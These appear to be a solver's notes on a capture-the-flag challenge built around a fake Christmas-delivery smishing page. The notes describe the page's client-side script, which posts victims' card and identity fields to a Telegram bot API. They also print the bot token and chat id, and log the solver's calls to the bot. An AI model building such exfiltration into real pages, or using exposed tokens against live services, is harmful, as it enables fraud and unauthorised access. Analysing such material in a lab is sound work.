# OP OMSTILLING 1: Lokkemad — notes

CTFd id 53, category OP OMSTILLING, dynamic ~633 pts. The first of the
BjældeID/smishing series. No files; a web instance.

## Premise

A contact-scam group has plagued Nordpolen for months. They lure victims to
their page with smishing, the victims type their details, then a scammer calls
as the victim's bank and uses the stolen details to sound credible. Finally the
victim is lured to a fake BjældeID page where the group steals the login token
and reaches the bank.

The task: "Min julepakke manglede åbenbart en lille restbetaling, før kanen
kunne køre videre, så jeg fulgte naturligvis linket og udfyldte mine
oplysninger." — a missing rest payment on a Christmas package; the narrator
followed the link and filled in their details. **Undersøg angrebskæden** —
investigate the attack chain and see whether there are relevant traces.

## Instance

`./bin/ctf instance 53 create` → Flask app, *Julelevering · restbeløb*.
The landing page is a payment form with seven fields, each with a placeholder
and an HTML pattern:

| field | placeholder | pattern |
| --- | --- | --- |
| reference | SAG-2412-018 | `SAG-2412-[0-9]{3}` |
| navn | Karla Kogle | — |
| telefon | +4500000421 | `\+450000[0-9]{4}` |
| cnr | CNR-2412-0421 | `CNR-[0-9]{4}-[0-9]{4}` |
| kortnummer | NISSE-2412-0042 | `NISSE-[0-9]{4}-[0-9]{4}` |
| udløb | 12/29 | `(0[1-9]|1[0-2])/[0-9]{2}` |
| kontrolcifre | 123 | `[0-9]{3}` |

POST to `/` returns 405 — the form is handled entirely client-side by
`levering.js`.

## The client-side chain (levering.js)

- `botToken = "9283249646:AAGpU_1g1XOUtTxBoMXfY9Vm7bkVZGdYJOc"`
- `sourceChatId = "-1005753301832"`
- On submit, it builds a lead string:
  `LEAD WEB | Sag: … | Navn: … | Telefon: … | CNR: … | Nissekort: … | Udløb: … | Kontrolcifre: … | Beløb: 12,24 kr.`
  and POSTs it to `https://api.telegram.org/bot<token>/sendMessage` with
  `chat_id=sourceChatId`.

So the "attack chain" is: smishing form → Telegram bot → a supergroup where
the scammers read the leads.

## The Telegram bot

`getMe` → bot **Nisserapser** (`@nisserapser_bot`), id 9283249646.
`getChat(-1005753301832)` → **403 Forbidden: bot is not a member of the
supergroup chat** — the bot cannot post to the target supergroup, but it CAN
read its own updates.

`getUpdates` shows only three updates:
- `LEAD WEB` (from user 8764617354, "j") — a lead message, but truncated to
  just the header, no fields.
- `Challenge broken??` (from Christian) — a complaint, not data.
- one empty update.

The lead messages in the update stream are truncated; the full lead text is
not visible through `getUpdates`. The bot is not a member of the supergroup,
so `getChat` on the target fails.

## Open leads

- A: the flag may be in the FULL lead text, which `getUpdates` truncates. Try
  `getUpdates` with a higher offset, or read the message via the supergroup
  once the bot is added.
- B: the placeholders give Karla Kogle's real data (SAG-2412-018, CNR-2412-0421,
  +4500000421, NISSE-2412-0042). These match challenge 54's CNR register card.
  The flag may be derivable from the same register.
- C: the "relevant traces" may be the stolen login token — the series' thread
  is that the group steals the BjældeID login token (challenge 55's bank
  session). Cross-reference with 54/55.
- D: maybe the flag is the bot's own response, or a message the scammers post
  in the supergroup that we can read via `getUpdates` if we scroll far enough.

## Status

Instance created 2026-12-05 18:29Z, 1 h TTL. Landing page and levering.js
captured. Telegram bot probed; the full lead text is the next thing to chase.
